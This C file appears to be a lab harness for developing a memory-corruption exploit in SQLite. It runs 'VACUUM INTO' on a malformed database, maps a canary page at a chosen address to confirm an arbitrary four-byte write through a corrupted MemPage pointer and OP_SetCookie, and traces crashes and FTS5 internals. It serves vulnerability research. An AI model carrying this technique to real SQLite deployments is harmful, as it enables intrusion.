/*
 * sim_arb.c - lab driver for the arb-write experiments (Linux x86_64, XZone sim).
 *
 * Same VACUUM semantics as the other sim drivers (sqlite3_open_v2 READONLY +
 * "VACUUM main INTO <out>"), plus a canary page mapped at
 * (heap high32 | XZ_PIVOT_LOW) - the same trick as agents/vdbe-rop/sim_pivot.c,
 * so a low32-only rewrite of MemPage.aData can point at the canary and a
 * second OP_SetCookie writes 4 chosen bytes there.
 *
 * env XZ_PIVOT_LOW   : low 32 bits of the canary page (hex, e.g. 40000000)
 * env NB_SETCOOKIE   : SetCookie trace (patch_arb.py)
 * env NB_FTSTAB      : Fts5FullTable init/free trace (patch_arb.py)
 * env NB_DBG         : Vdbe NBREADY/NBEXEC trace (dbg_patch.py)
 * env NB_TRACE/NB_LOG: XZone allocator trace (xz_sim.c)
 *
 * usage: sim_arb run <malformed.db> <out.db>
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <stdint.h>
#include <sys/mman.h>
#include <signal.h>
#include <ucontext.h>
#include <execinfo.h>
#include "sqlite3.h"

static volatile uint32_t *g_canary = 0;

extern void *nb_ftstabs[32];
extern int nb_nftstab;

static void nb_dump_ftstabs(const char *when){
  int i;
  for (i = 0; i < nb_nftstab && i < 32; i++) {
    unsigned char *p = (unsigned char *)nb_ftstabs[i];
    if (!p) continue;
    fprintf(stderr, "NBFTSTAB_DUMP(%s) i=%d ptr=%p iSavepoint=%08x pad=%08x pSortCsr=%p pConfig=%p pStorage=%p pGlobal=%p\n",
            when, i, (void *)p, (unsigned)*(int *)(p + 0x40), (unsigned)*(int *)(p + 0x44),
            *(void **)(p + 0x38), *(void **)(p + 0x18), *(void **)(p + 0x28), *(void **)(p + 0x30));
  }
}

static void nb_segv(int sig, siginfo_t *si, void *uc){
  void *bt[24];
  int n, i;
  fprintf(stderr, "NBSEGV sig=%d addr=%p rip=%p\n", sig, si ? si->si_addr : 0,
          (void *)((ucontext_t *)uc)->uc_mcontext.gregs[REG_RIP]);
  n = backtrace(bt, 24);
  for (i = 0; i < n; i++) fprintf(stderr, "  NBSEGV_BT[%d]=%p\n", i, bt[i]);
  if( g_canary ) fprintf(stderr, "XZ_PIVOT_AFTER_SEGV=%08x\n", *g_canary);
  nb_dump_ftstabs("segv");
  _exit(139);
}
static void nb_install(void){
  struct sigaction sa; memset(&sa, 0, sizeof(sa));
  sa.sa_sigaction = nb_segv; sa.sa_flags = SA_SIGINFO;
  sigaction(SIGSEGV, &sa, 0); sigaction(SIGBUS, &sa, 0);
}

unsigned char xz_fake_leaf[4096] __attribute__((used));

int main(int argc, char **argv) {
  sqlite3 *db = 0;
  char sql[2048];
  char *err = 0;
  int rc;
  const char *low;
  void *probe;
  uintptr_t base;
  nb_install();
  if (argc < 4 || strcmp(argv[1], "run") != 0) {
    fprintf(stderr, "usage: %s run <db> <out>\n", argv[0]);
    return 1;
  }
  low = getenv("XZ_PIVOT_LOW");
  if (low && low[0]) {
    probe = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (probe == MAP_FAILED) { perror("probe mmap"); return 1; }
    base = (((uintptr_t)probe & ~(uintptr_t)0xffffffffULL)
            | (uintptr_t)(strtoull(low, 0, 16) - 0x1000));
    munmap(probe, 0x1000);
    void *m = mmap((void *)base, 0x4000, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (m == MAP_FAILED) { perror("canary mmap"); return 1; }
    g_canary = (volatile uint32_t *)(base + 0x1000);
    *g_canary = 0x11111111u;
    fprintf(stderr, "XZ_PIVOT_CANARY=%p low=%08x\n", (void *)g_canary,
            (unsigned)(uintptr_t)g_canary);
  }
  fprintf(stderr, "XZ_FAKE_LEAF_ADDR=%p\n", (void *)xz_fake_leaf);
  rc = sqlite3_open_v2(argv[2], &db, SQLITE_OPEN_READONLY, 0);
  if (rc != SQLITE_OK) {
    fprintf(stderr, "open(%s) rc=%d: %s\n", argv[2], rc,
            db ? sqlite3_errmsg(db) : "(no db)");
    return 2;
  }
  remove(argv[3]);
  snprintf(sql, sizeof(sql), "VACUUM main INTO '%s'", argv[3]);
  rc = sqlite3_exec(db, sql, 0, 0, &err);
  printf("VACUUM main INTO '%s': rc=%d extended=%d err=%s\n",
         argv[3], rc, sqlite3_extended_errcode(db), err ? err : "(none)");
  sqlite3_free(err);
  sqlite3_close(db);
  if( g_canary ) fprintf(stderr, "XZ_PIVOT_VALUE=%08x qword=%08x%08x\n", *g_canary,
        ((volatile uint32_t *)g_canary)[1], ((volatile uint32_t *)g_canary)[0]);
  nb_dump_ftstabs("end");
  return rc == SQLITE_OK ? 0 : 3;
}
